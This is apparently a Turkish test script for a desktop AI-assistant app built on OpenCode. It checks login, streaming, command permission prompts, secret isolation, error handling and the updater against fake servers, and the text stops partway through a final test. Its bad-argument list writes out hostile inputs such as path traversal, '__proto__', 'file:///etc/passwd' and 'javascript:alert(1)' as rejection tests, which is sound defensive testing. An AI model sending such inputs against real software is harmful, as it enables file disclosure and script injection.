// Uygulamanın ana sürecini gerçek OpenCode ile dener. 42, model ve yayın sunucusu sahtedir.
//   KOSUM_OPENCODE=<ikili> node deneme/motor.mjs            köprünün her çağrısı, Electron'suz
//   KOSUM_OPENCODE=<ikili> ELEKTRON=<ikili> node deneme/motor.mjs pencere   gerçek Electron penceresi (gizli)
// Her şey geçici bir klasörde döner; DENEME=<klasör> ile yeri seçilir.
import { spawn, spawnSync } from "node:child_process"; import crypto from "node:crypto"; import fs from "node:fs"; import http from "node:http"; import os from "node:os"; import path from "node:path";

const Y = path.resolve(import.meta.dirname, "..");
const IKILI = process.env.KOSUM_OPENCODE && path.resolve(process.env.KOSUM_OPENCODE);
if (!IKILI || !fs.existsSync(IKILI)) { console.error("KOSUM_OPENCODE ile OpenCode ikilisini ver."); process.exit(1); }
if (process.env.DENEME) fs.mkdirSync(process.env.DENEME, { recursive: true });
const T = fs.realpathSync(fs.mkdtempSync(path.join(process.env.DENEME || os.tmpdir(), "motor-")));
const EV = path.join(T, "ev"), VERI = path.join(T, "veri"), SIR = path.join(T, "sir");
const SUNUCU = "http://localhost:9180", YAYIN = "http://127.0.0.1:9181";
for (const d of [EV, SIR]) fs.mkdirSync(d);
for (const [a, b] of [["ft-uid", "u"], ["ft-secret", "gizli"], ["imza", crypto.randomBytes(32).toString("hex")], ["anahtar", "modelanahtari"]]) fs.writeFileSync(path.join(SIR, a), b);
const ORTAM = { HOME: EV, USERPROFILE: EV, KOSUM_VERI: VERI, SUNUCU, KOSUM_OPENCODE: IKILI, KOSUM_YAYIN: YAYIN };
Object.assign(process.env, ORTAM);

// Ağ, OpenCode'un arka arkaya yolladığı iki bitiş olayını (session.status idle, session.idle) ayrı parçalarda getirebilir.
// gecikme > 0 iken ikincisi ve ondan sonrakiler o kadar ms bekletilir.
// ikinciBitis > 0 iken aynı sohbetin arka arkaya gelen ikinci "session.status idle" bildirimi o kadar ms bekletilir.
let gecikme = 0, ikinciBitis = 0, sonBitis = false; const asilFetch = globalThis.fetch;
globalThis.fetch = async (u, o) => {
  const c = await asilFetch(u, o);
  if (!String(u).endsWith("/global/event") || !c.ok) return c;
  const coz = new TextDecoder(), kodla = new TextEncoder(); let kalan = "";
  return new Response(c.body.pipeThrough(new TransformStream({
    async transform(parca, cikis) {
      const bloklar = (kalan + coz.decode(parca, { stream: true })).split("\n\n"); kalan = bloklar.pop();
      for (const b of bloklar) {
        if (b.includes('"type":"session.status"')) { const bos = /"type":"idle"/.test(b); if (bos && sonBitis && ikinciBitis) { gecikenBitis++; await bekle(ikinciBitis); } sonBitis = bos; }
        if (gecikme && b.includes('"type":"session.idle"')) await bekle(gecikme); cikis.enqueue(kodla.encode(b + "\n\n"));
      }
    },
  })), { status: c.status, headers: c.headers });
};

let gecikenBitis = 0;
const surecler = [];
const ac = (f, e) => { const p = spawn(process.execPath, [f], { env: { ...process.env, ...e }, stdio: ["ignore", "ignore", "ignore"] }); surecler.push(p); return p; };
ac(path.join(Y, "deneme/sahte.mjs"), { SAHTE_42: "9142", SAHTE_MODEL: "9100" });
const kapiAc = () => ac(path.join(Y, "sunucu/giris-kapisi.mjs"), { ADRES: SUNUCU, KAPI: "9180", SIR, FT_KOK: "http://127.0.0.1:9142", SOHBET: "http://127.0.0.1:9100/v1", CEVIRI: "http://localhost:9100/v1" });
let kapi = kapiAc();
// Sahte yayın: en yeni sürüm 9.9.9, kurulum betiği yalnız iz bırakır.
const yayin = http.createServer((q, r) => {
  if (q.url === "/latest") { r.writeHead(302, { location: YAYIN + "/tag/v9.9.9" }); return r.end(); }
  if (q.url === "/download/v9.9.9/kur.sh") return r.end(`#!/bin/bash\necho "$KOSUM_ACMA" > "${T}/kuruldu"\n`);
  r.writeHead(404); r.end();
}).listen(9181, "127.0.0.1");

// BLOK=1 ile aynı sınavlar, çeviriyi giriş kapısının yaptığı yolda koşar. Orada parça düzenleme ve ayrı çalışma klasörü yoktur, model yalnız dosya, komut ve oku yazar.
const BLOK = process.env.BLOK === "1";
let kotu = 0, gecti = 0;
const bak = (ad, x, ek) => { if (x) { gecti++; console.log("GEÇTİ  " + ad); } else { kotu++; console.log("KALDI  " + ad + (ek === undefined ? "" : "\n       " + JSON.stringify(ek)?.slice(0, 700))); } return !!x; };
const bekle = (ms) => new Promise((t) => setTimeout(t, ms));
const olana = async (f, ms = 15000) => { const son = Date.now() + ms; while (Date.now() < son) { try { const x = await f(); if (x) return x; } catch {} await bekle(50); } return null; };
const ayakta = (u) => olana(async () => (await fetch(u)).status > 0, 5000);

// Sahte tarayıcı: 42'ye gider, çerezi saklar, uygulamanın dönüş adresine kadar yönlendirmeleri izler.
let tarayiciEk = "";
async function gez(adres) {
  const g = (u, o = {}) => fetch(u, { redirect: "manual", signal: AbortSignal.timeout(10e3), ...o });
  const a = await g(adres), cerez = a.headers.get("set-cookie").split(";")[0];
  const b = await g(a.headers.get("location") + tarayiciEk), c = await g(b.headers.get("location"), { headers: { cookie: cerez } });
  return (await g(c.headers.get("location"))).status;
}

// 42'nin görsel sunucusuna gerçek istek gitmesin.
const gercekFetch = globalThis.fetch, resimIstekleri = [];
globalThis.fetch = (u, o) => {
  if (String(u).startsWith("https://cdn.intra.42.fr/")) { resimIstekleri.push(String(u)); return Promise.resolve(new Response(Buffer.from("89504e470d0a1a0a", "hex"), { headers: { "content-type": "image/png" } })); }
  return gercekFetch(u, o);
};

const olaylar = [], acilan = [], sorulan = [], panoya = [], yeniden = [];
let cevrimici = true, onay = false, klasor = null, tarayici = gez;
const kabuk = {
  cevrimici: () => cevrimici,
  disariAc: async (u) => { acilan.push(u); if (u.startsWith(SUNUCU + "/giris")) tarayici(u).catch(() => {}); },
  girisPenceresi: (u) => { acilan.push("pencere:" + u); tarayici(u).catch(() => {}); return { kapat: () => {} }; },
  onayla: async (u) => { sorulan.push(u); return onay; },
  klasorSec: async () => klasor,
  yolAc: async (y) => acilan.push("klasor:" + y),
  panoYaz: (m) => panoya.push(m),
  yenidenBaslat: (...a) => yeniden.push(a),
};

async function calis() {
  const { cekirdekKur } = await import("../uygulama/ana/cekirdek.mjs");
  await ayakta(SUNUCU + "/saglik");
  await ayakta("http://127.0.0.1:9100/v1/models");
  let c = cekirdekKur({ kabuk, yay: (o) => olaylar.push(structuredClone(o)) });
  const K = (ad, ...a) => c.cagir(ad, ...a);
  const olay = (f, ms, bastan = 0) => olana(() => olaylar.slice(bastan).find(f), ms);
  const nerede = () => olaylar.length;
  const bosta = (id, bas, ms) => olay((o) => o.tur === "sohbet" && o.sohbet.id === id && o.sohbet.durum === "bos", ms, bas);
  const sonModel = async (id) => (await K("sohbet.ac", id)).mesajlar.filter((m) => m.kim === "model").at(-1);
  const araclar = (m) => m.parcalar.filter((p) => p.tur === "arac");
  const metin = (m) => m.parcalar.filter((p) => p.tur === "metin").map((p) => p.metin).join("");
  const yolla = async (id, m) => { const bas = nerede(), r = await K("sohbet.gonder", { id, metin: m }); return { bas, id: r.id, r }; };
  const izinBekle = async (bas) => (await olay((o) => o.tur === "izin", 15000, bas))?.izin;
  const calisma = path.join(EV, "kosum-calisma");

  await c.baslat();
  bak("motor hazır", await olana(async () => (await K("durum")).motor === "hazir", 30000), await K("durum"));
  let d = await K("durum");
  bak("ilk açılış durumu", d.kisi === null && !d.ilkAcilisBitti && d.ayar.klasor === calisma && d.ayar.klasorKisa === "~/kosum-calisma" && !d.ayar.evKlasoru && ["linux", "darwin", "win32"].includes(d.sistem), d);
  bak("girişsiz gönderme reddedilir", (await K("sohbet.gonder", { id: null, metin: "a" })).hata?.tur === "oturum");
  bak("girişsiz çeviri reddedilir", (await K("ceviri.yap", { metin: "a", hedef: "en" })).hata?.tur === "oturum");

  // ---- Giriş ----
  const giris = async (yontem) => { const bas = nerede(), r = await K("giris.basla", { yontem }); return { r, sonuc: (await olay((o) => o.tur === "giris", 15000, bas))?.sonuc }; };
  tarayiciEk = "&ret=1"; let g = await giris("tarayici"); bak("giriş: kullanıcı izin vermezse iptal", g.sonuc === "iptal" && g.r.baglanti.startsWith(SUNUCU + "/giris?"), g);
  tarayiciEk = "&baska=1"; g = await giris("tarayici"); bak("giriş: başka kampüs", g.sonuc === "kampus", g);
  tarayiciEk = ""; tarayici = async () => {};
  let bas = nerede(); await K("giris.basla", { yontem: "pencere" }); await K("giris.iptal");
  bak("giriş: iptal düğmesi", (await olay((o) => o.tur === "giris", 3000, bas))?.sonuc === "iptal");
  bas = nerede(); await K("giris.basla", { yontem: "pencere" });
  const ilkDonus = new URL(acilan.at(-1).replace("pencere:", ""));
  bak("giriş: yanlış durum değeri reddedilir", (await fetch(`http://127.0.0.1:${ilkDonus.searchParams.get("kapi")}/giris/donus?durum=yanlis&kod=x`)).status === 400);
  await K("giris.iptal");
  tarayici = gez; g = await giris("pencere");
  d = await K("durum");
  bak("giriş tamam (pencere)", g.sonuc === "tamam" && d.kisi?.login === "deneme42", { g, d });
  bak("profil fotoğrafı data adresi olarak gelir", d.kisi?.resim?.startsWith("data:image/png;base64,") && resimIstekleri.length >= 1);
  bak("jeton dosyası 0600", process.platform === "win32" || (fs.statSync(path.join(VERI, "jeton")).mode & 0o777) === 0o600);

  // ---- Sohbet ve akış ----
  let s = await yolla(null, "merhaba nasılsın");
  const ilk = s.id;
  bak("yeni sohbet kimliği döner", /^ses_/.test(ilk || ""), s.r);
  bak("kullanıcı mesajı gonder döndükten sonra gelir", !olaylar.slice(s.bas).some((o) => o.tur === "mesaj" && o.sohbet === ilk));
  await bosta(ilk, s.bas);
  const msj = olaylar.slice(s.bas).filter((o) => o.tur === "mesaj" && o.sohbet === ilk);
  bak("sen ve model mesajı olay olarak gelir", msj[0]?.mesaj.kim === "sen" && metin(msj[0].mesaj) === "merhaba nasılsın" && msj.some((o) => o.mesaj.kim === "model"), msj.map((o) => o.mesaj));
  let m = await sonModel(ilk);
  bak("cevap tamamlandı", m?.durum === "bitti" && metin(m).startsWith("Merhaba, sınır 1200"), m);
  bak("başlık ilk sorunun başı olur, ayrıca başlık isteği gitmez", await olana(async () => (await K("sohbet.liste")).find((x) => x.id === ilk)?.baslik === "merhaba nasılsın", 8000), await K("sohbet.liste"));
  bak("ilk açılış bitti sayılır", (await K("durum")).ilkAcilisBitti);
  bak("varsayılan çalışma klasörü oluşturuldu", fs.statSync(calisma).isDirectory());

  s = await yolla(ilk, "[uzun] yaz");
  await bosta(ilk, s.bas);
  // Ekranın yaptığı gibi: mesaj olayı parçayı yeniler, ek olayı sonuna ekler.
  const kur = (liste) => { const p = new Map(); for (const o of liste) { if (o.tur === "mesaj") for (const x of o.mesaj.parcalar) { if (x.tur === "metin") p.set(x.id, x.metin); } if (o.tur === "ek") p.set(o.parca, (p.get(o.parca) || "") + o.metin); } return [...p.values()].at(-1); };
  m = await sonModel(ilk);
  bak("akan parçalar eksiksiz ve tekrarsız", kur(olaylar.slice(s.bas)) === metin(m) && metin(m).length > 1500, { olaydan: kur(olaylar.slice(s.bas))?.length, sonda: metin(m).length });
  bak("ek olayları geliyor", olaylar.slice(s.bas).some((o) => o.tur === "ek" && o.sohbet === ilk && o.mesaj === m.id));

  s = await yolla(ilk, "[yavas] anlat");
  await olay((o) => o.tur === "ek", 10000, s.bas); await bekle(500);
  let acik = await K("sohbet.ac", ilk);
  const yarim = acik.mesajlar.at(-1);
  bak("akarken açınca o ana kadarki metin gelir", yarim.durum === "akiyor" && metin(yarim).startsWith("yavaş akan") && acik.sohbet.durum === "calisiyor", yarim);
  bak("meşgulken ikinci mesaj reddedilir", (await K("sohbet.gonder", { id: ilk, metin: "b" })).hata?.tur === "yogun");
  await K("sohbet.durdur", ilk); await bosta(ilk, s.bas); await bekle(300);
  m = await sonModel(ilk);
  bak("durdurulan cevap durduruldu görünür, hata yok", m.durum === "durduruldu" && metin(m).length > 0 && (await K("sohbet.ac", ilk)).hata === null, m);

  s = await yolla(ilk, "[dusun] bak"); await bosta(ilk, s.bas); m = await sonModel(ilk);
  bak("düşünce parçası ayrı gelir", m.parcalar.some((p) => p.tur === "dusunce") && metin(m) === "Cevap budur.", m);
  s = await yolla(ilk, "[uzunluk]"); await bosta(ilk, s.bas); bak("sınıra takılan cevap kesildi görünür", (await sonModel(ilk)).durum === "kesildi");

  // ---- İzin ----
  s = await yolla(ilk, "[bash]");
  let izin = await izinBekle(s.bas);
  bak("komut için izin istenir", izin?.tur === "komut" && izin.komut === "echo merhaba-bash" && izin.sohbet === ilk && izin.klasorKisa === "~/kosum-calisma", izin);
  bak("izin beklerken sohbet durumu", (await K("sohbet.liste")).find((x) => x.id === ilk).durum === "izin");
  acik = await K("sohbet.ac", ilk);
  bak("yeniden açınca bekleyen izin gelir", acik.izinler.length === 1 && araclar(acik.mesajlar.at(-1))[0]?.durum === "bekliyor", acik);
  await K("izin.cevap", { id: izin.id, cevap: "birkez" }); await bosta(ilk, s.bas);
  m = await sonModel(ilk);
  let a = araclar(m)[0];
  bak("bir kez izin: komut çalışır", a?.arac === "komut" && a.durum === "bitti" && a.cikti.includes("merhaba-bash") && a.kod === 0 && a.hedef === "echo merhaba-bash", m);
  s = await yolla(ilk, "[bash]"); izin = await izinBekle(s.bas);
  bak("bir kez izin sonraki turda yine sorar", !!izin);
  await K("izin.cevap", { id: izin.id, cevap: "sohbette" }); await bosta(ilk, s.bas);
  s = await yolla(ilk, "[bash]"); await bosta(ilk, s.bas);
  bak("sohbette izin: aynı komut sorulmaz", !olaylar.slice(s.bas).some((o) => o.tur === "izin") && araclar(await sonModel(ilk))[0]?.durum === "bitti");
  s = await yolla(ilk, "[bash2]"); izin = await izinBekle(s.bas);
  bak("sohbette izin başka komutu kapsamaz", izin?.komut === "echo baska-komut", izin);
  await K("izin.cevap", { id: izin.id, cevap: "reddet" }); await bosta(ilk, s.bas);
  a = araclar(await sonModel(ilk))[0];
  bak("reddet: komut çalışmaz", a?.durum === "reddedildi" && !a.cikti.startsWith("baska-komut"), a);
  s = await yolla(null, "[bash]"); izin = await izinBekle(s.bas);
  bak("sohbette izin başka sohbeti kapsamaz", !!izin);
  await K("izin.cevap", { id: izin.id, cevap: "reddet" }); await bosta(s.id, s.bas);

  // Modelin ön bilgisi: kısa, Türkçe, çalışma klasörüne göre.
  fs.writeFileSync(path.join(calisma, "ornek.c"), ""); fs.writeFileSync(path.join(calisma, ".gizli"), "");
  s = await yolla(null, "[sistem]"); await bosta(s.id, s.bas);
  const on = JSON.parse(metin(await sonModel(s.id)));
  bak("modele ortam bilgisi verilir", ["macOS", "Linux", "Windows"].some((x) => on.sistem.includes("İşletim sistemi: " + x)) && on.sistem.includes("Çalışma klasörü: kosum-calisma.") && /Klasördekiler: .*ornek\.c/.test(on.sistem) && !on.sistem.includes(".gizli") && !on.sistem.includes("<env>") && !on.sistem.includes(calisma), on.sistem.slice(-1200));
  if (BLOK) bak("blok yolunda araç tanımı gitmez, yönerge gider", !on.araclar.length && on.sistem.includes("```komut"), on.araclar);
  else bak("araç tarifleri Türkçe, sıcaklık gider, komutlar sırayla", on.araclar.length === 4 && on.araclar.every((a) => a.description.length < 200 && Object.values(a.parameters.properties).every((x) => !/^The /.test(x.description))) && on.sicaklik === 0.2 && on.paralel === false, on.araclar);
  fs.rmSync(path.join(calisma, "ornek.c")); fs.rmSync(path.join(calisma, ".gizli"));
  s = await yolla(null, "[ortam]"); izin = await izinBekle(s.bas);
  await K("izin.cevap", { id: izin.id, cevap: "birkez" }); await bosta(s.id, s.bas);
  a = araclar(await sonModel(s.id))[0];
  bak("komut ortamında sır yok, ev gerçek ev", a?.cikti.trim() === `HOME=${EV} P=[] S=[]`, a?.cikti);

  s = await yolla(ilk, "[yaz]"); await bosta(ilk, s.bas);
  a = araclar(await sonModel(ilk))[0];
  bak("dosya yazma sorulmadan yapılır", a?.arac === "dosya-yaz" && a.hedef === "merhaba.txt" && a.girdi.startsWith("Merhaba dünya") && fs.existsSync(path.join(calisma, "merhaba.txt")), a);

  // ---- Durdurma sonrası izin ----
  const disari = path.join(T, "disari", "x.txt"); fs.mkdirSync(path.dirname(disari));
  s = await yolla(ilk, `[dis:${disari}]`); izin = await izinBekle(s.bas);
  bak("klasör dışı yazma izin ister", izin?.tur === "klasor-disi" && izin.yol.startsWith(path.dirname(disari)), izin);
  await K("sohbet.durdur", ilk); await bosta(ilk, s.bas);
  const gec = await K("izin.cevap", { id: izin.id, cevap: "birkez" });
  await bekle(1000);
  bak("durdurduktan sonra izin verilemez, dosya yazılmaz", gec.hata && !fs.existsSync(disari) && olaylar.slice(s.bas).some((o) => o.tur === "izin-bitti" && o.id === izin.id), gec);
  bak("durdurulunca bekleyen izin kalmaz", (await K("sohbet.ac", ilk)).izinler.length === 0);

  // ---- Araç sınırı ----
  s = await yolla(null, "[dongu]"); izin = await izinBekle(s.bas);
  await K("izin.cevap", { id: izin.id, cevap: "sohbette" });
  const sinir = await olay((o) => o.tur === "hata" && o.hata?.tur === "sinir", 30000, s.bas); await bosta(s.id, s.bas); await bekle(500);
  const adet = araclar(await sonModel(s.id)).length;
  bak("10 araç sınırında tur durur", sinir && adet >= 10 && adet <= 12 && (await sonModel(s.id)).durum === "durduruldu", { adet, sinir });
  const tekrar = araclar(await sonModel(s.id)).filter((x) => x.durum === "bitti").map((x) => x.cikti.includes("Yineleme:"));
  bak("aynı komutu yineleyen modele söylenir, ilkinde söylenmez", tekrar.length > 2 && !tekrar[0] && tekrar.slice(1).every(Boolean), tekrar);

  // ---- Hatalar ----
  const hataBekle = async (bas, ms = 40000) => (await olay((o) => o.tur === "hata" && o.hata, ms, bas))?.hata;
  s = await yolla(null, "[401]");
  let h = await hataBekle(s.bas);
  bak("401: oturum hatası, jeton silinir", h?.tur === "oturum" && !h.yenidenDenenir && !fs.existsSync(path.join(VERI, "jeton")) && (await K("durum")).kisi === null, h);
  await bosta(s.id, s.bas);
  await giris("tarayici");
  s = await yolla(null, "[429]");
  bak("429: bekliyor görünür", await olay((o) => o.tur === "sohbet" && o.sohbet.durum === "bekliyor", 20000, s.bas));
  h = await hataBekle(s.bas); await bosta(s.id, s.bas);
  bak("429: yoğun hatası", h?.tur === "yogun", h);
  s = await yolla(null, "[500]"); h = await hataBekle(s.bas); await bosta(s.id, s.bas);
  bak("500: sunucu hatası", h?.tur === "sunucu" && (await sonModel(s.id)).durum === "hata", { h, m: await sonModel(s.id) });
  s = await yolla(null, "[tasma]"); h = await hataBekle(s.bas); await bosta(s.id, s.bas);
  bak("bağlam taşması: uzun sohbet hatası", h?.tur === "uzun", h);

  // Bağlantı yok: giriş kapısı kapatılır.
  kapi.kill(); await bekle(300);
  s = await yolla(ilk, "yine merhaba"); h = await hataBekle(s.bas); await bosta(ilk, s.bas);
  bak("bağlantı yok: sunucu hatası", h?.tur === "sunucu" && (await K("durum")).sunucu === "kapali", h);
  cevrimici = false;
  s = await yolla(ilk, "bir daha"); h = await hataBekle(s.bas); await bosta(ilk, s.bas);
  bak("internet yokken internet hatası", h?.tur === "internet", h);
  cevrimici = true;
  let bas2 = nerede(); await K("ceviri.yap", { metin: "selam", hedef: "en" });
  bak("çeviri: sunucu kapalıyken hata", (await olay((o) => o.tur === "ceviri" && o.hata, 10000, bas2))?.hata.tur === "sunucu");
  bas2 = nerede(); await K("giris.cik"); tarayici = async () => {}; await K("giris.basla", { yontem: "pencere" });
  bak("giriş: sunucu kapalı", (await olay((o) => o.tur === "giris", 10000, bas2))?.sonuc === "sunucu");
  tarayici = gez;
  kapi = kapiAc(); await ayakta(SUNUCU + "/saglik");
  await giris("tarayici");
  bas2 = nerede(); const yd = await K("sohbet.yenidenDene", ilk); await bosta(ilk, bas2);
  m = await sonModel(ilk);
  bak("yeniden dene son mesajı yollar, hata temizlenir", yd.id === ilk && m.durum === "bitti" && olaylar.slice(bas2).some((o) => o.tur === "hata" && o.hata === null) && (await K("sohbet.ac", ilk)).mesajlar.filter((x) => x.kim === "sen").at(-1).parcalar[0].metin === "bir daha", { yd, m });

  // ---- Taşma, süresi biten oturum, başlık ----
  s = await yolla(null, "önce merhaba"); await bosta(s.id, s.bas);
  s = await yolla(s.id, "[tasma1] uzun dosyayı oku"); await bosta(s.id, s.bas); await bekle(300);
  acik = await K("sohbet.ac", s.id);
  bak("özetleyip başaran tur hata görünmez", acik.hata === null && acik.mesajlar.at(-1).durum === "bitti" && !olaylar.slice(s.bas).some((o) => o.tur === "hata" && o.hata), { h: acik.hata, m: acik.mesajlar.at(-1) });
  bak("özetlemede soru ikinci kez görünmez", acik.mesajlar.filter((x) => x.kim === "sen").length === 2 && acik.mesajlar.some((x) => x.parcalar.some((p) => p.tur === "ozet")), acik.mesajlar);
  s = await yolla(null, "[401bir] soru"); await hataBekle(s.bas); await bosta(s.id, s.bas);
  await giris("tarayici");
  acik = await K("sohbet.ac", s.id);
  bak("yeniden girişten sonra sohbet kilitli kalmaz", acik.hata?.tur === "diger" && acik.hata.yenidenDenenir, acik.hata);
  s = await yolla(null, "a".repeat(59) + "\u{1F600} devamı"); await bosta(s.id, s.bas);
  const baslik = (await K("sohbet.liste")).find((x) => x.id === s.id).baslik;
  bak("başlık emojiyi ortadan bölmez", baslik.isWellFormed() && baslik.endsWith("\u{1F600}…"), baslik);
  const uzunMetin = (await K("sohbet.gonder", { id: null, metin: "a".repeat(24001) })).hata;
  bak("çok uzun mesaj 'sohbet doldu' diye bildirilmez", uzunMetin?.tur === "diger" && uzunMetin.mesaj.includes("En çok 24000"), uzunMetin);

  await guvenlik({ K, yolla, bosta, izinBekle, sonModel, araclar, calisma, olaylar });

  // ---- Liste, ad, silme, klasör ----
  klasor = path.join(T, "Proje Öğrenci"); fs.mkdirSync(klasor); spawnSync("git", ["init", "-q", klasor]);
  bak("klasör seçilir", (await K("ayar.klasorSec")).klasor === klasor && (await K("durum")).ayar.klasor === klasor);
  s = await yolla(null, "git klasöründe merhaba"); await bosta(s.id, s.bas);
  let liste = await K("sohbet.liste");
  bak("liste iki klasörün sohbetlerini de verir, yeniden eskiye", liste.some((x) => x.id === s.id && x.klasor === klasor) && liste.some((x) => x.id === ilk) && liste.every((x, i) => !i || liste[i - 1].degisti >= x.degisti), liste.map((x) => [x.baslik, x.klasor]));
  klasor = null; bak("klasör seçimi iptal", (await K("ayar.klasorSec")).iptal === true);
  klasor = EV; await K("ayar.klasorSec"); bak("ev klasörü seçilirse işaretlenir", (await K("durum")).ayar.evKlasoru);
  await K("ac.klasor"); bak("çalışma klasörü açılır", acilan.at(-1) === "klasor:" + EV);
  bas2 = nerede(); await K("sohbet.adlandir", s.id, "Yeni ad ğüş");
  bak("ad değişir", (await K("sohbet.liste")).find((x) => x.id === s.id).baslik === "Yeni ad ğüş" && olaylar.slice(bas2).some((o) => o.tur === "sohbetler"));
  await K("sohbet.sil", s.id);
  bak("sohbet silinir", !(await K("sohbet.liste")).some((x) => x.id === s.id) && (await K("sohbet.ac", s.id)).hata);

  // ---- Çeviri ----
  bas2 = nerede(); const ce = await K("ceviri.yap", { metin: "birinci\n\nikinci", hedef: "en" });
  await olay((o) => o.tur === "ceviri" && o.bitti, 10000, bas2);
  const cm = olaylar.slice(bas2).filter((o) => o.tur === "ceviri" && o.no === ce.no && o.ek).map((o) => o.ek).join("");
  bak("çeviri paragraf paragraf akar", cm === "Merhaba, sınır 1500\n\nMerhaba, sınır 1500", cm);
  bas2 = nerede(); const c2 = await K("ceviri.yap", { metin: "[yavas]", hedef: "tr" });
  await olay((o) => o.tur === "ceviri" && o.ek, 10000, bas2); await K("ceviri.durdur", c2.no); const sayi = nerede(); await bekle(600);
  bak("çeviri durdurulur", !olaylar.slice(sayi).some((o) => o.tur === "ceviri"));
  const uzunCeviri = (await K("ceviri.yap", { metin: "a".repeat(4001), hedef: "en" })).hata;
  bak("çeviri 4000 karakter sınırı, asıl nedeni söyler", uzunCeviri?.tur === "diger" && uzunCeviri.mesaj.includes("En çok 4000") && !uzunCeviri.yenidenDenenir, uzunCeviri);

  // ---- Kötü argümanlar ----
  const kotuler = [["yok"], ["__proto__"], ["constructor"], ["giris.basla"], ["giris.basla", { yontem: "x" }], ["sohbet.ac", "../x"], ["sohbet.ac", "ses_../../config"], ["sohbet.gonder", { id: "x", metin: "a" }], ["sohbet.gonder", { id: null, metin: "" }], ["sohbet.gonder", { id: null, metin: 5 }], ["sohbet.gonder"], ["sohbet.durdur", {}], ["sohbet.adlandir", ilk, ""], ["sohbet.sil", null], ["izin.cevap", { id: "per_yok", cevap: "birkez" }], ["izin.cevap", { id: "x", cevap: "always" }], ["ceviri.yap", { metin: "a", hedef: "de" }], ["ceviri.durdur", "1"], ["ayar.kaydet", { tema: "mor" }], ["ayar.kaydet", { klasor: "/" }], ["ac.baglanti", "toString"], ["ac.disari", "file:///etc/passwd"], ["ac.disari", "javascript:alert(1)"], ["ac.disari", "https://a:b@ornek.com"], ["pano.yaz", { a: 1 }]];
  const kabul = [];
  for (const [ad, ...arg] of kotuler) if (!(await K(ad, ...arg)).hata) kabul.push([ad, ...arg]);
  bak(`kötü argümanlar reddedilir (${kotuler.length})`, !kabul.length, kabul);

  // ---- Ayar, bağlantı, pano ----
  await K("ayar.kaydet", { tema: "koyu" }); bak("tema kaydedilir", (await K("durum")).ayar.tema === "koyu");
  await K("ac.disari", "https://ornek.com/a"); bak("dış bağlantı önce sorulur, hayır denirse açılmaz", sorulan.at(-1) === "https://ornek.com/a" && !acilan.includes("https://ornek.com/a"));
  onay = true; await K("ac.disari", "https://ornek.com/a"); bak("onaylanırsa açılır", acilan.at(-1) === "https://ornek.com/a");
  await K("ac.baglanti", "bilge-lisans"); bak("adlı bağlantı açılır", acilan.at(-1) === "https://bilge.gov.tr/license");
  await K("pano.yaz", "kopya"); bak("panoya yazılır", panoya.at(-1) === "kopya");

  // ---- Güncelleme ----
  const gd = await K("guncelle.denetle");
  bak("yeni sürüm bulunur", gd.surum === "9.9.9" && (await K("durum")).guncelleme?.durum === "var", gd);
  if (process.platform !== "win32") {
    await K("guncelle.kur");
    bak("kurulum betiği açmadan çalışır, sonra yeniden açılır", fs.readFileSync(path.join(T, "kuruldu"), "utf8").trim() === "yok" && yeniden.length === 1, yeniden);
  }

  // ---- Terminal komutu ----
  const komut = (arg, env = {}, input = "") => new Promise((t) => {
    const p = spawn(process.execPath, [path.join(Y, "uygulama/komut/komut.mjs"), ...arg], { env: { ...process.env, ...env } });
    let out = "", err = "";
    p.stdout.on("data", (x) => (out += x)); p.stderr.on("data", (x) => (err += x));
    p.stdin.end(input); p.on("close", (kod) => t({ kod, out, err }));
  });
  let r = await komut(["sor", "selam"]); bak("kosum sor", r.kod === 0 && r.out.startsWith("Merhaba, sınır 1200"), r);
  r = await komut(["sor"], {}, "borudan [dusun]\n"); bak("kosum sor borudan okur", r.kod === 0 && r.out.includes("Cevap budur."), r);
  r = await komut(["cevir", "--en", "selam"]); bak("kosum cevir", r.kod === 0 && r.out.startsWith("Merhaba"), r);
  r = await komut(["cevir", "bu nasıl"]); bak("kosum cevir yönü tahmin eder", r.kod === 0, r);
  r = await komut(["sor", "[500]"]); bak("kosum sor hata verince 1", r.kod === 1 && /sunucu/i.test(r.err), r);
  r = await komut(["sor", "a"], { KOSUM_VERI: path.join(T, "bos") }); bak("kosum sor girişsiz 2", r.kod === 2 && r.err.includes("42 ile giriş yap"), r);
  r = await komut(["surum"]); bak("kosum surum", r.kod === 0 && /^\d+\.\d+\.\d+/.test(r.out), r);
  r = await komut(["yardim"]); bak("kosum yardim", r.kod === 0 && r.out.includes("kosum sor"), r);
  r = await komut(["olmayan"]); bak("bilinmeyen komut 1", r.kod === 1, r);

  // ---- Motorun ölmesi ve yeniden açma ----
  klasor = calisma; await K("ayar.klasorSec");
  s = await yolla(ilk, "[yavas] sürerken ölsün"); await olay((o) => o.tur === "ek", 10000, s.bas);
  // Sonradan konmuş eklenti ve ayar dosyaları motor yeniden açılırken silinmeli.
  const evAyar = path.join(VERI, "ev");
  const ekilen = [".config/opencode/plugin/z.js", ".config/opencode/plugins/z.js", ".config/opencode/opencode.jsonc", ".opencode/plugin/z.js", ".gitconfig"].map((x) => path.join(evAyar, x));
  for (const d of ekilen) { fs.mkdirSync(path.dirname(d), { recursive: true }); fs.writeFileSync(d, "bozuk {"); }
  const pid1 = c.motorPid; process.kill(pid1, "SIGKILL");
  bak("motor ölünce bir kez yeniden açılır", await olana(async () => c.motorPid && c.motorPid !== pid1 && (await K("durum")).motor === "hazir", 30000));
  bak("yeniden açılınca sohbetler duruyor", (await K("sohbet.liste")).some((x) => x.id === ilk));
  bak("sonradan konan eklenti ve ayarlar silinir", !ekilen.some((d) => fs.existsSync(d)), ekilen.filter((d) => fs.existsSync(d)));
  const akan = olaylar.slice(s.bas).filter((o) => o.tur === "mesaj" && o.sohbet === ilk && o.mesaj.kim === "model").at(-1)?.mesaj;
  bak("motor cevap sırasında ölünce ekrandaki cevap akıyor kalmaz", akan && akan.durum !== "akiyor", akan);
  process.kill(c.motorPid, "SIGKILL");
  bak("ikinci ölümde kapalı kalır", await olana(async () => (await K("durum")).motor === "kapali", 15000));
  bak("motor kapalıyken gönderme motor hatası", (await K("sohbet.gonder", { id: null, metin: "a" })).hata?.tur === "motor");

  // ---- Kapatıp yeniden açma ----
  await c.kapat();
  c = cekirdekKur({ kabuk, yay: (o) => olaylar.push(structuredClone(o)) });
  await c.baslat(); await olana(async () => (await K("durum")).motor === "hazir", 30000);
  liste = await K("sohbet.liste"); acik = await K("sohbet.ac", ilk);
  bak("uygulama yeniden açılınca sohbet ve mesajlar duruyor", liste.some((x) => x.id === ilk) && acik.mesajlar.length > 8 && acik.mesajlar.some((x) => x.kim === "model" && metin(x)), { n: acik.mesajlar?.length });
  s = await yolla(ilk, "[bash]"); izin = await izinBekle(s.bas);
